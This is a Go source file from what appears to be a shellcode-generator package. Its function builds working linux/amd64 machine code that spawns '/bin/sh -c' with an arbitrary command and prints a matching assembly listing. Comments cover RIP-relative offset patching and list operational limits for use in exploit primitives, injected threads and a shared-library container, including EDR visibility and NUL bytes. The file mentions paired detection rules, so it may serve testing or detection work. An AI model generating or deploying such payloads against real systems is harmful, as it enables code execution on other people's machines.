package scgen

import (
	"fmt"
	"strings"
)

// linux/amd64 syscall numbers. Different from BOTH arm64 ABIs: the number goes
// in eax, the instruction is SYSCALL, and execve is 59 rather than 221.
const (
	linuxAMD64SysExit   = 60
	linuxAMD64SysExecve = 59
)

// linuxAMD64Exec builds execve("/bin/sh", {"/bin/sh", "-c", cmd, NULL}, NULL)
// for linux/amd64.
//
// WHY THE LAYOUT IS COMPUTED DIFFERENTLY FROM THE arm64 STUBS. There, every
// instruction is four bytes, so the string table starts at a number that can be
// counted. Here the instructions are 1 to 7 bytes, so the code is assembled
// FIRST and the string offsets are derived from its actual length — and the
// RIP-relative displacements then have to be measured from the end of each LEA,
// which is not where the instruction starts.
//
// That is a two-pass problem, and it is solved by emitting the three LEAs with
// placeholder displacements, measuring, and patching. Guessing the code length
// and writing it down as a constant is how a stub ends up LEA-ing into the
// middle of its own string table.
func linuxAMD64Exec(cmd string) (Result, error) {
	if cmd == "" {
		return Result{}, fmt.Errorf("scgen: linux/amd64 exec needs a command")
	}
	if strings.ContainsRune(cmd, 0) {
		return Result{}, fmt.Errorf("scgen: the command contains a NUL byte; it is embedded as a " +
			"C string, so the payload would silently truncate at that point")
	}

	path := []byte("/bin/sh\x00")
	dashC := []byte("-c\x00")
	cmdB := append([]byte(cmd), 0)

	// Pass one: emit with zero displacements and record where each LEA ENDS,
	// because that is what RIP holds when the displacement is applied.
	build := func(dPath, dDashC, dCmd int32) ([]byte, [3]int) {
		var code []byte
		var ends [3]int
		code = append(code, leaRIP(regRDI, dPath)...)
		ends[0] = len(code)
		code = append(code, leaRIP(regRSI, dDashC)...)
		ends[1] = len(code)
		code = append(code, leaRIP(regRDX, dCmd)...)
		ends[2] = len(code)
		// argv is pushed in REVERSE so that rsp ends up pointing at argv[0].
		code = append(code, pushImm8(0)...)     // argv[3] = NULL
		code = append(code, pushReg(regRDX)...) // argv[2] = cmd
		code = append(code, pushReg(regRSI)...) // argv[1] = "-c"
		code = append(code, pushReg(regRDI)...) // argv[0] = path
		code = append(code, movRegReg64(regRSI, regRSP)...)
		code = append(code, xorRegReg32(regRDX, regRDX)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysExecve)...)
		code = append(code, syscallIns()...)
		// Only reached if execve failed. Exiting rather than falling through
		// into the string table, which would execute "/bin/sh" as code.
		code = append(code, movImm32(regRDI, 1)...)
		code = append(code, movImm32(regRAX, linuxAMD64SysExit)...)
		code = append(code, syscallIns()...)
		return code, ends
	}

	probe, ends := build(0, 0, 0)
	codeLen := len(probe)
	offPath := codeLen
	offDashC := offPath + len(path)
	offCmd := offDashC + len(dashC)

	code, ends2 := build(
		int32(offPath-ends[0]),
		int32(offDashC-ends[1]),
		int32(offCmd-ends[2]),
	)
	// The displacements are all small, so the encodings keep their length and
	// the second pass must land identically. Asserting it rather than assuming:
	// if an encoding ever became length-dependent, every offset would be wrong
	// by a few bytes and the payload would execute a string.
	if len(code) != codeLen || ends2 != ends {
		return Result{}, fmt.Errorf("scgen: the second pass changed the code layout "+
			"(%d bytes vs %d, ends %v vs %v) — the offsets computed from pass one are invalid",
			len(code), codeLen, ends2, ends)
	}
	code = append(code, path...)
	code = append(code, dashC...)
	code = append(code, cmdB...)

	listing := []string{
		fmt.Sprintf("lea  rdi, [rip+%d]      ; rdi = \"/bin/sh\"  (string at +%d)",
			offPath-ends[0], offPath),
		fmt.Sprintf("lea  rsi, [rip+%d]      ; rsi = \"-c\"       (string at +%d)",
			offDashC-ends[1], offDashC),
		fmt.Sprintf("lea  rdx, [rip+%d]      ; rdx = the command (string at +%d)",
			offCmd-ends[2], offCmd),
		"push 0                  ; argv[3] = NULL",
		"push rdx                ; argv[2] = cmd",
		"push rsi                ; argv[1] = \"-c\"",
		"push rdi                ; argv[0] = path",
		"mov  rsi, rsp           ; rsi = argv",
		"xor  edx, edx           ; rdx = envp = NULL",
		fmt.Sprintf("mov  eax, %d            ; __NR_execve", linuxAMD64SysExecve),
		"syscall",
		"mov  edi, 1             ; only reached if execve failed",
		fmt.Sprintf("mov  eax, %d            ; __NR_exit", linuxAMD64SysExit),
		"syscall",
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
		fmt.Sprintf("+%d: \"-c\"", offDashC),
		fmt.Sprintf("+%d: %q", offCmd, cmd),
	}

	return Result{
		Code:    code,
		Listing: listing,
		RestGaps: []string{
			"IT SPAWNS A SHELL. /bin/sh -c puts the whole command line in front of anything " +
				"watching execve — auditd, eBPF, any EDR. This is a payload for getting code " +
				"running, not for staying unnoticed.",
			"NO NULL-FREE FORM. The strings are NUL-terminated and every MOV imm32 carries three " +
				"zero bytes, so this cannot travel down a path that stops at a NUL. Bad bytes are " +
				"reported with offsets; nothing is rewritten, because avoiding a byte needs an " +
				"encoder with a decoder stub and there is none here.",
			"NO FORK. execve REPLACES the calling process. In the .so container that means the " +
				"program the user launched never runs, which is extremely visible.",
			"THE STACK IS USED FOR argv. The payload pushes four words below the current rsp. In " +
				"a context where rsp is not valid or not writable — some exploit primitives, some " +
				"injected-thread setups — this faults instead of running.",
			"NO ANTI-ANALYSIS. \"/bin/sh\" sits in the bytes as plain ASCII, and the syscall " +
				"sequence is the textbook one. Both are what the paired rules anchor on.",
		},
	}, nil
}
